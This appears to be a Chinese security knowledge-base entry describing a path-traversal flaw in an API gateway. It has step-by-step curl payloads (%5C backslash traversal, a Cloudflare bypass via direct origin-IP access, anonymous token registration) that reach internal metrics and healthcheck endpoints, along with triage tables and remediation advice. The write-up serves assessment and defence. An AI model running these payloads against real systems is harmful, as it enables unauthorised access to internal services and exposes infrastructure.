# API 网关路径参数 decode-then-concat + %5C 反斜杠穿越（绕过 Cloudflare 直打源站）

## 1. 根因

网关代码形如：

```csharp
var p   = HttpUtility.UrlDecode(operationParam);            // 先解码
var url = $"https://{downstreamHost}/api/v1/WhiteList/{p}/{uid}";  // 再字符串拼接
return await client.GetAsync(url);                          // 异常时把 url 写进 detail
```

三个缺陷叠加：

1. **decode-then-concat**：解码后的值直接进 URL 语义，结构字符可控；
2. **错误详情反射**：未捕获异常把「下游服务基址 + 拼接后完整 URL」写进 `detail`，注入效果可观测、内部拓扑泄露；
3. **下游 .NET 路径归一化**：`\` 被当成 `/` 处理 ⇒ `..%5C..%5C` 等价 `../../`，而前置 AWS ALB 只拒 `%2F`（400 awselb）、放行 `%5C`。

```text
    客户端                      Cloudflare            源站 ALB             网关(Kestrel)          下游微服务(.NET)
  %5C 穿越  ──(edge 403)──✗      │                       │                      │                       │
  %5C 穿越  ────────直连─────────┴──── 放行 %5C ─────────►│ UrlDecode → "\"        │ path 归一化 \ → /      │
                                                         │ concat into URL ──────►│ /swagger/v1/...        │
```

## 2. 前置条件

- 网关端点把某一路径段原样拼进下游 URL（形如 `GET /<App>/<param>?api-version=1`）；
- 任一有效 Bearer 令牌（匿名注册即签发的最省事）；
- 能拿到**源站 ALB IP** 并直连（本例通过子域解析/历史 DNS 得到），且源站接受真实 Host/SNI；
- 客户端保留原始路径：`curl --path-as-is`（不加则 curl 本地把 `..` 归一化掉 → 必然假阴性）；
  不走系统代理：`--noproxy '*'`（否则 `--resolve` 无效、或代理页造出假 403/假 200）。

## 3. 复现

```bash
H=<GATEWAY_HOST>            # 例如某 API 网关子域，需与本条同构：/<App>/<param>?api-version=1
ORIGIN_IP=<ALB_IP>          # 源站 ALB 公网 IP
APP=WhiteList
TS=$(date +%s)

# 0) 零凭据入场：匿名注册取令牌（无邮箱验证/无人机校验）
TOK=$(curl -s --noproxy '*' -X POST "https://$H/business-account/register?api-version=1" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"qa-$TS@example-openmail.cc\",\"password\":\"<REDACTED>\",\"origen\":1,\"version\":1}" \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')

# 1) 基线：确认 %5C 被解码 + 被下游归一化（没有这一步不要下穿越结论）
curl -sk --noproxy '*' --path-as-is --resolve $H:443:$ORIGIN_IP \
  -H "Authorization: Bearer $TOK" "https://$H/$APP/a%5Cb?api-version=1"
# 期望 404，detail: ".../api/v1/WhiteList/a/b/<uid>"   ← 分隔符生效

# 2) 穿越到下游服务根：swagger 文档
curl -sk --noproxy '*' --path-as-is --resolve $H:443:$ORIGIN_IP \
  -H "Authorization: Bearer $TOK" \
  "https://$H/$APP/..%5C..%5C..%5C..%5Cswagger%5Cv1%5Cswagger.json?api-version=1"
# 期望 404，detail: "... Service https://<downstream-svc>.<domain>/swagger/v1/swagger.json/<uid>"

# 3) 真实命中内部 Prometheus /metrics（非 JSON 触发反序列化错误 = 最硬证据）
curl -sk --noproxy '*' --path-as-is --resolve $H:443:$ORIGIN_IP \
  -H "Authorization: Bearer $TOK" \
  "https://$H/$APP/..%5C..%5C..%5C..%5Cmetrics%3Fx?api-version=1"
# 期望 500 {"detail":"'#' is an invalid start of a value. Path: $ | LineNumber: 0 | BytePositionInLine: 0."}

# 4) 真实命中内部 /healthcheck（JSON 被取到但 DTO 不匹配）
curl -sk --noproxy '*' --path-as-is --resolve $H:443:$ORIGIN_IP \
  -H "Authorization: Bearer $TOK" \
  "https://$H/$APP/..%5C..%5C..%5C..%5Chealthcheck%3Fx?api-version=1"
# 期望 500 {"detail":"The JSON value could not be converted to <Ns>.IOLStatusCode. Path: $.status"}
```

> `%3Fx` 的用途：把查询串 `?x` 一起塞进下游路径后仍然带上外层 `api-version`，
> 保证网关正常路由、下游拿到的是 `/healthcheck` 而非 `/healthcheck?x` 被提前截断；可按目标调整。

## 4. 判据表

| 观察 | 结论 | 定级 |
|---|---|---|
| detail 只反射原路径/原参数 | 纯信息泄露（内部服务名+实例路径） | low |
| detail 反射的下游路径**已变**成 `/swagger/v1/...` 等越界路径 | 路径改写成立（穿越成功），但未证明下游真实返回数据 | medium |
| 500 报 JSON 解析错误（`'#' invalid start`） | 真实取到 Prometheus `/metrics` | **high** |
| 500 报 DTO 转换错误（`Path: $.status`） | 真实取到 `/healthcheck` | **high** |
| 业务端点响应随注入改变 | 影响真实下游请求（参见 kb#1646 的 `%23` 业务 A/B 法） | high |

## 5. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 403 + 5668B `Attention Required! | Cloudflare` | 还在走 CF；确认 `--resolve` 生效（响应头应为 `Server: Kestrel`、无 `cf-ray`）。本机代理会吃掉 `--resolve`，必须 `--noproxy '*'` 或改 `--connect-to $H:443:$ORIGIN_IP:443` |
| 400 + `awselb` | 用了 `%2F`/`%2f`；ALB 在源站层自己拒，换 `%5C` |
| `..%2F` 全 403 / 400，`..%5C` 放行 | 正常现象，正是本条的绕过点 |
| 404 但 detail 仍是 `/api/v1/WhiteList/...` | 网关未 decode-then-concat，或该 App 前缀不拼路径；换端点/换 `<App>` |
| 穿越后路径被吃掉一层 | 增减 `..%5C` 层数；本例基路径为 `/api/v1/WhiteList/{p}/{uid}`，4 层到服务根 |
| 401 / 空体 | 令牌过期（约 15 min）或漏 `api-version` |
| 200 但无 detail | 下游真的返回了该路径内容（另一种成功形态），保存正文即可 |

## 6. 边界

- **只读**：全程 GET；穿越到下游写接口前先评估业务影响。
- **host 不可改**：目标 host 由网关固定，参数只落在 path 段 ⇒ 性质是「下游路径改写 / 受限 SSRF」，
  不是任意主机 SSRF。别报成完整 SSRF。
- **依赖下游路径归一化**：下游是 .NET（把 `\`→`/`）时成立；Java/Tomcat 下游不归一化 `\`，
  需要改用 `..;/`、`%2e%2e/` 等（并重新评估边缘放行情况）。
- **本条推翻 kb#1646 的「穿越已证否」边界**：那条是在 Cloudflare 前置下测的 15+ 编码变体全灭；
  本条换入口（源站 ALB 直连）+ 换字符（`%5C`）后成立。

## 7. 修复建议

1. 路径参数严格白名单：`^[A-Za-z0-9_-]{1,64}$`；
2. 拼接使用 `UriBuilder.Path` 分段/`Uri.EscapeDataString` 逐段编码，禁止字符串 concat；
3. ALB / Ingress 层统一拒绝 `%5C` 与裸反斜杠；
4. 对下游调用做路径前缀校验（规范化后必须仍在基路径内）；
5. 错误响应不回显下游 URL / 服务域名。